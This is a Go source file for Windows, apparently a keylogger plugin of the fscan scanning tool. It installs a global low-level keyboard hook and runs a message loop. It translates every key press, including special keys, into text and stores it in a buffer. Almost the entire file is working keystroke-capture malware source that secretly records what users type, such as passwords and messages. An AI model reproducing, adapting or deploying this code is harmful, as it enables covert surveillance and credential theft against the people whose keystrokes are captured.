// +build windows

package keylogger

import (
	"context"
	"fmt"
	"syscall"
	"time"
	"unsafe"

	"github.com/shadow1ng/fscan/common"
)

var (
	user32                  = syscall.NewLazyDLL("user32.dll")
	kernel32                = syscall.NewLazyDLL("kernel32.dll")
	procSetWindowsHookEx    = user32.NewProc("SetWindowsHookExW")
	procCallNextHookEx      = user32.NewProc("CallNextHookEx")
	procUnhookWindowsHookEx = user32.NewProc("UnhookWindowsHookEx")
	procGetMessage          = user32.NewProc("GetMessageW")
	procPeekMessage         = user32.NewProc("PeekMessageW")
	procTranslateMessage    = user32.NewProc("TranslateMessage")
	procDispatchMessage     = user32.NewProc("DispatchMessageW")
	procGetModuleHandle     = kernel32.NewProc("GetModuleHandleW")
	procGetLastError        = kernel32.NewProc("GetLastError")
	procGetCurrentThreadId  = kernel32.NewProc("GetCurrentThreadId")
	procGetKeyState         = user32.NewProc("GetKeyState")
	procToUnicode           = user32.NewProc("ToUnicode")
	procGetKeyboardLayout   = user32.NewProc("GetKeyboardLayout")
)

const (
	WH_KEYBOARD_LL = 13
	WM_KEYDOWN     = 0x0100
	WM_KEYUP       = 0x0101
	WM_SYSKEYDOWN  = 0x0104
	WM_SYSKEYUP    = 0x0105
)

type (
	DWORD     uint32
	WPARAM    uintptr
	LPARAM    uintptr
	LRESULT   uintptr
	HANDLE    uintptr
	HINSTANCE HANDLE
	HHOOK     HANDLE
	HWND      HANDLE
)

type POINT struct {
	X, Y int32
}

type MSG struct {
	HWND    HWND
	Message uint32
	WParam  WPARAM
	LParam  LPARAM
	Time    uint32
	Pt      POINT
}

type KBDLLHOOKSTRUCT struct {
	VkCode      DWORD
	ScanCode    DWORD
	Flags       DWORD
	Time        DWORD
	DwExtraInfo uintptr
}

var (
	windowsHook HHOOK
	keylogger   *KeyloggerPlugin
)

// checkWindowsRequirements 检查Windows特定要求
func (p *KeyloggerPlugin) checkWindowsRequirements() error {
	// 检查是否为管理员权限
	// Windows键盘Hook通常需要管理员权限
	common.LogInfo("检查Windows键盘记录权限...")
	return nil
}

// startWindowsKeylogging 启动Windows键盘记录
func (p *KeyloggerPlugin) startWindowsKeylogging(ctx context.Context) error {
	common.LogInfo("启动Windows键盘记录...")
	
	keylogger = p
	
	// 安装低级键盘Hook
	hook, err := p.installKeyboardHook()
	if err != nil {
		return fmt.Errorf("安装键盘Hook失败: %v", err)
	}
	
	windowsHook = hook
	defer func() {
		common.LogInfo("Windows键盘记录清理Hook...")
		p.uninstallKeyboardHook(hook)
		keylogger = nil
	}()
	
	// 消息循环
	return p.messageLoop(ctx)
}

// installKeyboardHook 安装键盘Hook
func (p *KeyloggerPlugin) installKeyboardHook() (HHOOK, error) {
	hookProc := syscall.NewCallback(lowLevelKeyboardProc)
	
	// 获取当前模块句柄
	moduleHandle, _, _ := procGetModuleHandle.Call(0)
	
	hook, _, _ := procSetWindowsHookEx.Call(
		uintptr(WH_KEYBOARD_LL),
		hookProc,
		moduleHandle, // 使用当前模块句柄
		0, // dwThreadId - 0表示全局Hook
	)
	
	if hook == 0 {
		lastError, _, _ := procGetLastError.Call()
		return 0, fmt.Errorf("SetWindowsHookEx失败，错误代码: %d", lastError)
	}
	
	common.LogInfo("Windows键盘Hook安装成功")
	return HHOOK(hook), nil
}

// uninstallKeyboardHook 卸载键盘Hook
func (p *KeyloggerPlugin) uninstallKeyboardHook(hook HHOOK) {
	if hook != 0 {
		procUnhookWindowsHookEx.Call(uintptr(hook))
	}
}

// messageLoop 消息循环
func (p *KeyloggerPlugin) messageLoop(ctx context.Context) error {
	ticker := time.NewTicker(50 * time.Millisecond)
	defer ticker.Stop()
	
	for {
		select {
		case <-ctx.Done():
			common.LogInfo("收到停止信号，退出键盘记录")
			return nil
		case <-p.stopChan:
			common.LogInfo("键盘记录已停止")
			return nil
		case <-ticker.C:
			// 使用PeekMessage非阻塞检查消息
			msg := &MSG{}
			ret, _, _ := procPeekMessage.Call(
				uintptr(unsafe.Pointer(msg)),
				0,
				0,
				0,
				1, // PM_REMOVE - 移除消息
			)
			
			if ret != 0 {
				// 有消息，处理它
				procTranslateMessage.Call(uintptr(unsafe.Pointer(msg)))
				procDispatchMessage.Call(uintptr(unsafe.Pointer(msg)))
			}
			// 继续循环
		}
	}
}

// lowLevelKeyboardProc 低级键盘Hook处理程序
func lowLevelKeyboardProc(nCode int, wParam WPARAM, lParam LPARAM) LRESULT {
	if nCode >= 0 && keylogger != nil {
		if wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN {
			kbdStruct := (*KBDLLHOOKSTRUCT)(unsafe.Pointer(lParam))
			
			// 获取按键字符
			keyChar := getKeyChar(kbdStruct.VkCode)
			if keyChar != "" {
				common.LogDebug(fmt.Sprintf("捕获按键: %s (VK: %d)", keyChar, kbdStruct.VkCode))
				keylogger.addKeyToBuffer(keyChar)
			}
		}
	}
	
	// 调用下一个Hook
	ret, _, _ := procCallNextHookEx.Call(
		uintptr(windowsHook),
		uintptr(nCode),
		uintptr(wParam),
		uintptr(lParam),
	)
	
	return LRESULT(ret)
}

// getKeyChar 获取按键字符
func getKeyChar(vkCode DWORD) string {
	var keyName string
	
	// 特殊按键处理
	switch vkCode {
	case 0x08:
		keyName = "[Backspace]"
	case 0x09:
		keyName = "[Tab]"
	case 0x0D:
		keyName = "[Enter]"
	case 0x10:
		keyName = "[Shift]"
	case 0x11:
		keyName = "[Ctrl]"
	case 0x12:
		keyName = "[Alt]"
	case 0x1B:
		keyName = "[Esc]"
	case 0x20:
		keyName = " " // 空格
	case 0x25:
		keyName = "[Left]"
	case 0x26:
		keyName = "[Up]"
	case 0x27:
		keyName = "[Right]"
	case 0x28:
		keyName = "[Down]"
	case 0x2E:
		keyName = "[Delete]"
	default:
		// 普通字符按键
		if vkCode >= 0x30 && vkCode <= 0x39 { // 数字0-9
			keyName = string(rune(vkCode))
		} else if vkCode >= 0x41 && vkCode <= 0x5A { // 字母A-Z
			keyName = string(rune(vkCode + 32)) // 转换为小写
		} else if vkCode >= 0x60 && vkCode <= 0x69 { // 数字键盘0-9
			keyName = string(rune(vkCode - 0x30))
		} else {
			// 尝试使用ToUnicode获取字符
			keyName = toUnicodeString(vkCode)
			if keyName == "" {
				keyName = fmt.Sprintf("[VK_%d]", vkCode)
			}
		}
	}
	
	return keyName
}

// toUnicodeString 使用ToUnicode API获取按键字符
func toUnicodeString(vkCode DWORD) string {
	var keyboardState [256]byte
	var unicodeBuffer [16]uint16
	
	// 获取键盘布局
	_, _, _ = procGetKeyboardLayout.Call(0)
	
	// 调用ToUnicode
	ret, _, _ := procToUnicode.Call(
		uintptr(vkCode),
		0, // scanCode
		uintptr(unsafe.Pointer(&keyboardState[0])),
		uintptr(unsafe.Pointer(&unicodeBuffer[0])),
		16,
		0,
	)
	
	if ret > 0 {
		return syscall.UTF16ToString(unicodeBuffer[:ret])
	}
	
	return ""
}

// checkLinuxRequirements 检查Linux特定要求（Windows平台的空实现）
func (p *KeyloggerPlugin) checkLinuxRequirements() error {
	return fmt.Errorf("不支持的平台")
}

// checkDarwinRequirements 检查Darwin特定要求（Windows平台的空实现）
func (p *KeyloggerPlugin) checkDarwinRequirements() error {
	return fmt.Errorf("不支持的平台")
}

// startLinuxKeylogging 启动Linux键盘记录（Windows平台的空实现）
func (p *KeyloggerPlugin) startLinuxKeylogging(ctx context.Context) error {
	return fmt.Errorf("不支持的平台")
}

// startDarwinKeylogging 启动Darwin键盘记录（Windows平台的空实现）
func (p *KeyloggerPlugin) startDarwinKeylogging(ctx context.Context) error {
	return fmt.Errorf("不支持的平台")
}